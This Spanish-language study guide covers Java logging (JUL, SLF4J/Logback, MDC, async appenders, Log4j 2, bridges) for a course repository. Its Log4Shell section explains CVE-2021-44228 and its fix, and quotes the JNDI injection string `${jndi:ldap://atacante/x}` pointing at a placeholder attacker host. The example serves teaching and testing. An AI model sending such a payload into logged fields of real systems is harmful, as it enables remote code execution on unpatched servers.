# 01 · `logging` — Logging desde el principio y por dentro

<!-- toc -->
## Índice

- [01 · `logging` — Logging desde el principio y por dentro](#01--logging--logging-desde-el-principio-y-por-dentro)
  - [Qué vas a aprender](#qué-vas-a-aprender)
  - [Teoría](#teoría)
    - [1. Por qué hay tantas librerías](#1-por-qué-hay-tantas-librerías)
    - [2. JUL: las ideas de todos](#2-jul-las-ideas-de-todos)
    - [3. SLF4J y Logback](#3-slf4j-y-logback)
    - [4. El MDC y los hilos](#4-el-mdc-y-los-hilos)
    - [5. Logging asíncrono](#5-logging-asíncrono)
    - [6. Log4j 2 y Log4Shell](#6-log4j-2-y-log4shell)
    - [7. Puentes y conflictos](#7-puentes-y-conflictos)
    - [8. Los logs de la JVM y lo demás](#8-los-logs-de-la-jvm-y-lo-demás)
  - [Cómo correrla](#cómo-correrla)
  - [Recorrido sugerido](#recorrido-sugerido)
  - [Mapa del código](#mapa-del-código)
  - [Para profundizar](#para-profundizar)
  - [Estado](#estado)
<!-- /toc -->

**Sección:** `13-logging` · **Paquete:** `dev.raul.oskar.learning.java.logging` (módulos `jul`, `logback`, `log4j2`, `conflicts`) · **Lección:** 54 de 79
**Enlaces:** [temario](../../Temario.md#13--logging--logging-desde-el-principio-y-por-dentro) · [ejercicios](../../../13-logging/Exercises.md) · [código](../../../13-logging/) · [pruebas de logback](../../../13-logging/logback/src/test/java/dev/raul/oskar/learning/java/logging/logback/LogbackTest.java)

> Guía de estudio: teoría, mapa del código y fuentes. Enlaces revisados el 2026-12-23.

[↑ Volver al índice](#índice)

## Qué vas a aprender

Cómo funciona el logging en Java y por qué hay tantas librerías: JUL, la fachada SLF4J con Logback, Log4j 2 y los
puentes que juntan todo en un solo backend. Por dentro: la jerarquía de loggers y la additividad, el costo de un log
apagado, la ubicación que se infiere recorriendo la pila, el MDC que no cruza a otros hilos, el appender asíncrono
que descarta y por qué un mensaje con `${jndi:...}` ya no hace nada. Cuatro módulos, uno por backend, más uno de
conflictos.

[↑ Volver al índice](#índice)

## Teoría

### 1. Por qué hay tantas librerías

La historia explica el desorden: `System.out`, Log4j 1 (1999–2001), JUL en el JDK [1.4] (2002), Jakarta Commons
Logging (2002, fachada con descubrimiento dinámico), SLF4J (2005, fachada con *binding* estático), Logback (2006),
Log4j 2 (2014), `System.Logger` [9] (2017), Log4Shell (2021) y SLF4J 2 (2022, providers por `ServiceLoader`). Las
librerías eligieron cada una su API, y una app termina con tres o cuatro a la vez. La solución es **una fachada en el
código (SLF4J) y un solo backend**, con puentes para lo demás (sección 7). La tabla completa está en el temario.

### 2. JUL: las ideas de todos

`java.util.logging` tiene todas las piezas que luego copiaron los demás (módulo `jul`, `JulTest`):

- **Jerarquía por nombre**: `jt1.tienda.pedidos` es hijo de `jt1.tienda` por los puntos. Sin nivel propio, **hereda**
  el del padre (`levelsAreInheritedThroughTheDottedHierarchy`).
- **Additividad**: un registro también sube a los handlers del padre. Es el origen de los logs duplicados, y se apaga
  con `setUseParentHandlers(false)` (`additivitySendsEachRecordToTheParentHandlersToo`).
- **Costo de un log apagado**: `logger.fine("total: " + calculo())` evalúa la concatenación aunque FINE esté apagado;
  con un `Supplier`, no (`aSupplierIsNotEvaluatedWhenTheLevelIsOff`).
- **Ubicación inferida**: nadie pasa la clase ni el método. JUL los calcula **recorriendo la pila** la primera vez que
  alguien los pide, y tiene que ser dentro de la llamada al logger (`JulLab.Capture` los pide en `publish`;
  `locationInformationIsInferredByWalkingTheStack`). Por eso `%C.%M:%L` es caro en cualquier librería.
- Los parámetros usan la sintaxis de `MessageFormat` (`{0}`, no `{}`), y **`System.Logger`** [9] va a JUL por
  defecto (`systemLoggerRoutesToJulByDefault`).

### 3. SLF4J y Logback

SLF4J es la fachada; Logback, su implementación nativa (módulo `logback`, `LogbackTest`):

- Mensajes con `{}` y la **API fluida** de SLF4J 2 con pares clave-valor para logging estructurado
  (`parameterizedMessagesAndTheFluentApi`).
- La misma additividad que JUL, con `setAdditive(false)` (`additivityDuplicatesThroughInheritedAppenders`), y niveles
  que cambian en runtime, como lo hace un endpoint de administración (`levelsChangeAtRuntime`).
- Un **patrón** convierte eventos en líneas: `%-5level [%X{correlationId}] %logger{0} - %msg%n`
  (`aPatternTurnsEventsIntoLines`).
- Logback lee el MDC, el hilo y los argumentos **de forma perezosa**. Un evento guardado para después hay que
  "prepararlo" mientras sigue en el hilo que registró (`Logs.list`, como hace el `AsyncAppender`).

→ [Manual de Logback][logback]

### 4. El MDC y los hilos

El **MDC** (*Mapped Diagnostic Context*) guarda datos por petición, como un correlation id, en un **`ThreadLocal`**.
Una tarea enviada a un pool corre en otro hilo y **no lo ve**. Hay que decorar el executor para que copie el MDC de
quien envía (`Logs.withMdc`, `theMdcDoesNotCrossToAPoolUnlessTheExecutorCarriesIt`). Pasa lo mismo con
`CompletableFuture` (ejercicio 8). Con hilos virtuales, los `ScopedValue` [25] son la alternativa
(`concurrency25`, ejercicio 9).

### 5. Logging asíncrono

Escribir a disco en el hilo de la petición cuesta. El **`AsyncAppender`** de Logback encola los eventos y otro hilo los
escribe. Si la cola se llena (un disco lento), con `discardingThreshold` **tira TRACE, DEBUG e INFO** y conserva WARN
y ERROR; con `neverBlock`, tampoco bloquea si se llena del todo
(`anAsyncAppenderDropsLowLevelEventsWhenItsQueueFills`: se pierden INFOs, el ERROR llega). Los async loggers de
Log4j 2 usan el ring buffer del LMAX Disruptor (ejercicio 12). En los dos casos, si la JVM muere, se pierde lo que
estaba en la cola.

### 6. Log4j 2 y Log4Shell

Log4j 2 (módulo `log4j2`, `Log4j2Test`) es una reescritura con plugins, async loggers y modo sin basura.
`ThreadContext` es su MDC, y tiene lambdas para mensajes caros y marcadores.

**Log4Shell** (CVE-2021-44228): hasta 2.14, los mensajes interpretaban *lookups*. Un usuario que escribía
`${jndi:ldap://atacante/x}` en un campo que se registraba hacía que el servidor consultara JNDI y cargara una clase
remota: ejecución de código. Afectó a quien "no usaba Log4j", porque llegaba como dependencia transitiva. El arreglo
de fondo (2.17) fue **quitar los lookups de los mensajes**: hoy se registran tal cual
(`messagesNoLongerRunLookupsAfterLog4Shell`). En la **configuración** siguen funcionando, por ejemplo
`${java:version}` en el patrón (`lookupsStillWorkInTheConfigurationPattern`).

→ [Log4j: seguridad][log4j-security]

### 7. Puentes y conflictos

El módulo `conflicts` (`ConflictsTest`) junta tres APIs en Logback:

- **`jul-to-slf4j`**: `SLF4JBridgeHandler` reemplaza los handlers de JUL por uno que reenvía a SLF4J. Cuidado: JUL
  arma el `LogRecord` antes de preguntar el nivel, y para evitarlo está el `LevelChangePropagator` (ejercicio 18).
- **Commons Logging 1.3+** detecta SLF4J solo. Antes hacía falta reemplazarlo por `jcl-over-slf4j`
  (`julAndCommonsLoggingEndUpInLogback`).
- **SLF4J 2 encuentra su provider con `ServiceLoader`** (`slf4jFindsItsProviderWithServiceLoader`). En JVMs hijas con
  classpaths armados a propósito (los jars que copia `maven-dependency-plugin` a `target/jars`), dos providers dan
  "Class path contains multiple SLF4J providers" y SLF4J elige uno
  (`twoProvidersMakeSlf4jChooseOneAndComplain`). Sin ninguno: "No SLF4J providers were found", NOP, y **los mensajes
  de la app se pierden en silencio** (`noProviderMeansSilenceWithAWarning`).
- **No combinar puentes opuestos**: `log4j-over-slf4j` con `slf4j-reload4j` forma un ciclo infinito (ejercicio 17).
  Se diagnostica con `mvn dependency:tree` y se arregla con exclusiones.

→ [SLF4J: códigos de error y providers][slf4j-codes]

### 8. Los logs de la JVM y lo demás

- La JVM tiene sus propios logs, que no son de la app: unified logging `-Xlog` [9] (`gc`, `safepoint`, `class+load`),
  `jcmd VM.log` para cambiarlo en caliente, `hs_err_pid` y JFR (ejercicio 7; lecciones `gc` y `clidiagnostics`).
- **Logging estructurado** en JSON (`logstash-logback-encoder`, `JsonTemplateLayout`, ECS) y correlación con trazas
  de OpenTelemetry (ejercicios 10 y 22). En contenedores se escribe a stdout y la rotación queda fuera de la app.
- **Seguridad**: inyección CRLF (líneas falsificadas), datos personales y secretos enmascarados, y el log como vector
  de DoS (ejercicios 14, 15 y 23).

[↑ Volver al índice](#índice)

## Cómo correrla

```bash
./mvnw -f 13-logging/pom.xml test                                                        # los cuatro módulos
./mvnw -f 13-logging/pom.xml -pl logback exec:java -Dlesson=logging.logback               # SLF4J + Logback con MDC
./mvnw -f 13-logging/pom.xml -pl log4j2 exec:java -Dlesson=logging.log4j2                 # un ${jndi:...} inofensivo
./mvnw -f 13-logging/pom.xml -pl conflicts exec:java -Dlesson=logging.conflicts           # tres APIs, un backend
```

[↑ Volver al índice](#índice)

## Recorrido sugerido

1. `jul`: `JulLab.java` y `JulTest.java`.
2. `logback`: `Logs.java` y `LogbackTest.java`.
3. `log4j2`: `Memory.java` y `Log4j2Test.java`.
4. `conflicts`: `Bridges.java`, `Hello.java` y `ConflictsTest.java`, con el `pom.xml` que copia los jars.

[↑ Volver al índice](#índice)

## Mapa del código

| Módulo · archivo | Qué muestra | Símbolos | Lo prueba |
|---|---|---|---|
| `jul` · `JulLab.java` | Handler de captura y formato de una línea | `Capture`, `OneLine`, `capture` | `JulTest` |
| `logback` · `Logs.java` | Appenders por código, patrón y MDC en un executor | `list`, `pattern`, `withMdc` | `LogbackTest` |
| `log4j2` · `Memory.java` | Un appender en memoria conectado por código | `attach`, `lines` | `Log4j2Test` |
| `conflicts` · `Bridges.java`, `Hello.java` | Puente JUL → SLF4J y un programa para JVMs hijas | `routeJulToSlf4j` | `ConflictsTest` |
| `*/Main.java` | Recorrido de cada módulo | `main` | `MainTest` |

[↑ Volver al índice](#índice)

## Para profundizar

**Documentación oficial**

- [Manual de Logback][logback] (logback.qos.ch) y [códigos de SLF4J][slf4j-codes] (slf4j.org).
- [Log4j 2][log4j] y [su página de seguridad][log4j-security] (logging.apache.org).
- [JEP 264: `System.Logger`][jep264] (openjdk.org).

[↑ Volver al índice](#índice)

## Estado

- **Hecho:** cuatro módulos con 22 pruebas (`JulTest` 6, `LogbackTest` 6, `Log4j2Test` 5, `ConflictsTest` 5); SLF4J, Logback,
  Log4j 2 y Commons Logging fijados; 25 ejercicios (6 🎤) y su ⚡ (fachada de logging propia); 0 resueltos en
  `practice/`.
- **Falta:** resolver los ejercicios.

[↑ Volver al índice](#índice)

[logback]: https://logback.qos.ch/manual/
[slf4j-codes]: https://www.slf4j.org/codes.html
[log4j]: https://logging.apache.org/log4j/2.x/
[log4j-security]: https://logging.apache.org/security.html
[jep264]: https://openjdk.org/jeps/264
